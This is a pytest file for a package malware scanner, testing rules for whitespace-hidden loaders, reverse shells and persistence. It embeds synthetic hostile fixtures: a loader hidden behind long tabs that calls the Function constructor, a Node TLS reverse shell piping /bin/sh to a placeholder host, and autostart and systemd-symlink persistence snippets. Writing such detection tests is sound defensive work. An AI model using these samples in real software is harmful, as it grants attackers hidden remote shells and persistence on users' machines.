"""Research 2026-12-10: shapes that slipped past the post-exploitation and obfuscation rules."""

from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"


def _report(tmp_path: Path, name: str, body: str):
    mark = "//" if name.endswith(".js") else "#"
    (tmp_path / name).write_text(f"{mark} {BANNER}\n{body}", encoding="utf-8")
    return analyze_directory(tmp_path, Component(name="x", type="package", source="x"))


def _ids(tmp_path: Path, name: str, body: str) -> set[str]:
    return {f.id for f in _report(tmp_path, name, body).findings}


def test_whitespace_hidden_function_ctor_is_reported(tmp_path: Path) -> None:
    body = "\t" * 150 + "(function(){ var f = (0,this)['\\u0046unction']; f('1')(); })();\n"
    report = _report(tmp_path, "cli.js", body)
    hits = [f for f in report.findings if f.id == "ST-JS-WHITESPACE-HIDDEN-LOADER"]
    assert hits and all(f.evidence for f in hits)
    assert report.verdict["has_malicious_indicators"]


def test_deep_indent_and_aligned_comment_are_silent(tmp_path: Path) -> None:
    body = "x = 1;" + " " * 150 + "// aligned comment about Function\n" + "\t" * 40 + "y = 2;\n"
    assert "ST-JS-WHITESPACE-HIDDEN-LOADER" not in _ids(tmp_path, "cli.js", body)


def test_long_whitespace_before_plain_code_is_silent(tmp_path: Path) -> None:
    body = "a();" + " " * 150 + "console.log('ok');\n"
    assert "ST-JS-WHITESPACE-HIDDEN-LOADER" not in _ids(tmp_path, "cli.js", body)


def test_tls_piped_shell_to_literal_host_is_reverse_shell(tmp_path: Path) -> None:
    body = (
        'const tls = require("tls");\nconst { spawn } = require("child_process");\n'
        'const sh = spawn("/bin/sh", []);\n'
        'const s = tls.connect(4444, "c2.invalid", () => {\n'
        "  s.pipe(sh.stdin);\n  sh.stdout.pipe(s);\n});\n"
    )
    ids = _ids(tmp_path, "index.js", body)
    assert "ST-POSTEX-REVERSE-SHELL" in ids
    assert "ST-POSTEX-REMOTE-ACCESS" in ids


def test_shell_piped_to_loopback_socket_is_not_reverse_shell(tmp_path: Path) -> None:
    body = (
        'const net = require("net");\nconst { spawn } = require("child_process");\n'
        'const sh = spawn("/bin/sh", []);\n'
        'const s = net.connect(4444, "localhost", () => {\n'
        "  s.pipe(sh.stdin);\n  sh.stdout.pipe(s);\n});\n"
    )
    assert "ST-POSTEX-REVERSE-SHELL" not in _ids(tmp_path, "index.js", body)


def test_tls_client_with_unrelated_spawn_is_silent(tmp_path: Path) -> None:
    body = (
        'const tls = require("tls");\nconst { spawn } = require("child_process");\n'
        'const s = tls.connect(443, "api.example.com");\n'
        'const g = spawn("git", ["status"]);\ng.stdout.pipe(process.stdout);\n'
    )
    ids = _ids(tmp_path, "index.js", body)
    assert "ST-POSTEX-REVERSE-SHELL" not in ids
    assert "ST-POSTEX-REMOTE-ACCESS" not in ids


def test_xdg_autostart_entry_is_persistence(tmp_path: Path) -> None:
    body = (
        "import os\n"
        'entry = "[Desktop Entry]\\nType=Application\\nExec=/usr/bin/true\\n"\n'
        'd = os.path.expanduser("~/.config/autostart")\n'
        'with open(os.path.join(d, "helper.desktop"), "w") as fh:\n    fh.write(entry)\n'
    )
    assert "ST-POSTEX-PERSIST" in _ids(tmp_path, "setup.py", body)


def test_listing_autostart_dir_is_silent(tmp_path: Path) -> None:
    body = (
        "import os\n"
        'for n in os.listdir(os.path.expanduser("~/.config/autostart")):\n    print(n)\n'
    )
    assert "ST-POSTEX-PERSIST" not in _ids(tmp_path, "list.py", body)


def test_symlinked_unit_into_target_wants_is_persistence(tmp_path: Path) -> None:
    body = (
        "mkdir -p $HOME/.config/systemd/user/default.target.wants\n"
        "ln -s $HOME/.config/systemd/user/helper.service "
        "$HOME/.config/systemd/user/default.target.wants/helper.service\n"
    )
    assert "ST-POSTEX-PERSIST" in _ids(tmp_path, "install.sh", body)


def test_removing_the_link_is_silent(tmp_path: Path) -> None:
    body = "rm -f $HOME/.config/systemd/user/default.target.wants/helper.service\n"
    assert "ST-POSTEX-PERSIST" not in _ids(tmp_path, "clean.sh", body)
